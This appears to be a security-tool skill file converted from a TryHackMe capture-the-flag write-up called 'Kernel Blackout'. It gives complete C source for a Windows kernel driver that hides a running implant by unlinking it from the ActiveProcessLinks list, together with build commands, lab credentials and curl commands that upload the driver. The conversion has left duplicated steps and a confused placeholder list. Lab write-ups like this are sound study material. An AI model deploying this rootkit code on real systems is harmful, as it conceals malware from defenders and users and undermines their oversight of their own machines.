---
id: challenge-kernel-blackout-7affd8
name: Kernel Blackout
description: Blue pill: trust user-mode APIs. Red pill: manipulate kernel structures directly. You get two Windows instances in a dedicated lab: Objectives: Connect with the Blackout VPN profile (not Premium/KoTH) RDP (or remote build) on MalwareDev Write a driver that unlinks implant.exe from ActiveProcessLinks Upload blackout.sys to the Target web UI Confirm the implant disappears from the process list and retrieve the flag Important: Killing implant.exe does not award the flag. The process must stay running but hidden.
category: web
triggers: [kernel blackout, file_upload, tryhackme, kernel, blackout]
tools: [curl, file, smbclient]
artifacts: [.log]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: elyasuuuuu-write-up-509d392d37ee
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# Kernel Blackout

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `elyasuuuuu-write-up-509d392d37ee.json` (`TECH-E1282D0E8EA88B9B`)
**Source validation:** `imported`

## When to use

- Kernel Blackout
- file_upload
- TryHackMe

## Steps

### 1. Prerequisites

MalwareDev credentials:

**Expected:** User: Administrator Pass: KernelKernel2323

### 2. VPN setup

This room uses its own OpenVPN config (*-blackout-*.ovpn). Other THM VPNs (Premium 10.129.x, KoTH 10.10.x) will not route {target_ip}/24. Use --interface tun1 with curl if your machine has multiple VPN tunnels active.

```bash
# Stop other VPNs first
sudo kill $(cat /tmp/thm-premium-vpn.pid 2>/dev/null) $(cat /tmp/koth-vpn.pid 2>/dev/null) 2>/dev/null

sudo openvpn --config ~/path/to/Elyasuuuuu-blackout-*.ovpn \
  --disable-dco --daemon --log /tmp/blackout-vpn.log --writepid /tmp/blackout-vpn.pid

# Verify — expect {target_ip}/24 via tun1 (interface name may vary)
ip route | grep 10.200
ping -c 2 {target_ip}
```

### 3. Web interfaces

Both hosts serve a React SPA on port 80. The backend API lives on port 8000: Before deployment: You should see implant.exe with "has_implant": true.

```bash
curl --interface tun1 http://{target_ip}:8000/api/processes
```

### 4. Logic

1. Walk the ActiveProcessLinks list starting from the current process context. 2. Compare ImageFileName at offset 0x450 to implant.exe. 3. On match, rewire neighbors: prev->Flink = next next->Blink = prev 4. Point the target's own Flink/Blink to itself (avoids BSOD if the kernel revisits the node). Reference source (hide.c): Alternative approach: start from PsInitialSystemProcess and loop with a safety counter (also works in writeups).

```bash
#include 

#define OFFSET_ACTIVE_LINKS 0x2e8
#define OFFSET_IMAGE_NAME   0x450

void HideProcess(char* processName) {
    PEPROCESS startProcess = PsGetCurrentProcess();
    PEPROCESS currentProcess = startProcess;

    do {
        PSTR name = (PSTR)((PUCHAR)currentProcess + OFFSET_IMAGE_NAME);

        if (strstr(name, processName)) {
            PLIST_ENTRY listEntry = (PLIST_ENTRY)((PUCHAR)currentProcess + OFFSET_ACTIVE_LINKS);

            if (listEntry->Flink != NULL && listEntry->Blink != NULL) {
                listEntry->Blink->Flink = listEntry->Flink;
                listEntry->Flink->Blink = listEntry->Blink;
                listEntry->Flink = listEntry;
                listEntry->Blink = listEntry;
            }
            return;
        }

        PLIST_ENTRY nextLink = (PLIST_ENTRY)((PUCHAR)currentProcess + OFFSET_ACTIVE_LINKS);
        currentProcess = (PEPROCESS)((PUCHAR)nextLink->Flink - OFFSET_ACTIVE_LINKS);

    } while (currentProcess != startProcess);
}

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {
    UNREFERENCED_PARAMETER(DriverObject);
    UNREFERENCED_PARAMETER(RegistryPath);
    HideProcess("implant.exe");
    return STATUS_SUCCESS;
}
```

### 5. Option A — RDP (recommended)

1. Copy hide.c to the Desktop (or write it in VS Code, pre-installed). 2. Open x64 Native Tools Command Prompt for VS 2022 (Start Menu shortcut). 3. Run the build script.

```bash
rdesktop -u Administrator -p 'KernelKernel2323' {target_ip}
```

### 6. Build script (`kbuild.bat`)

Gotcha: MalwareDev ships Visual Studio Build Tools 2022, not the Community edition. The vcvars64.bat path is: Output: blackout.sys (~3–4 KB). Documented artifact: @echo off call "C:\Program Files (x86)\Microsoft Visual Studio\2022\BuildTools\VC\Auxiliary\Build\vcvars64.bat" cl.exe /D_AMD64_ /I"C:\Program Files (x86)\Windows Kits\10\Include\10.0.19041.0\km" /c hide.c link.exe /DRIVER /RELEASE /SUBSYSTEM:NATIVE /ENTRY:DriverEntry hide.obj ntoskrnl.lib /LIBPATH:"C:\Program Files (x86)\Windows Kits\10\Lib\10.0.19041.0\km\x64" /OUT:blackout.sys

**Expected:** C:\Program Files (x86)\Microsoft Visual Studio\2022\BuildTools\VC\Auxiliary\Build\vcvars64.bat

### 7. Build script (`kbuild.bat`) (command 2)

Gotcha: MalwareDev ships Visual Studio Build Tools 2022, not the Community edition. The vcvars64.bat path is: Output: blackout.sys (~3–4 KB).

```bash
cd C:\Users\Administrator\Desktop
kbuild.bat
```

**Expected:** C:\Program Files (x86)\Microsoft Visual Studio\2022\BuildTools\VC\Auxiliary\Build\vcvars64.bat

### 8. Via curl (from Linux)

Expected JSON response includes driver name, size, and SHA-256 hash.

```bash
curl --interface tun1 -X POST -F "file=@blackout.sys" \
  http://{target_ip}:8000/api/upload
```

### 9. Stage 4 — Verification

Refresh the Target page or query the API: Success indicators: The implant is still running in kernel space — only userland enumeration is blinded.

```bash
curl --interface tun1 http://{target_ip}:8000/api/processes
```

## Placeholders to review

`OFFSET_ACTIVE_LINKS`, `OFFSET_IMAGE_NAME`, `PEPROCESS`, `PSTR`, `PUCHAR`, `PLIST_ENTRY`, `NULL`, `NTSTATUS`, `PDRIVER_OBJECT`, `PUNICODE_STRING`, `UNREFERENCED_PARAMETER`, `STATUS_SUCCESS`, `POST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
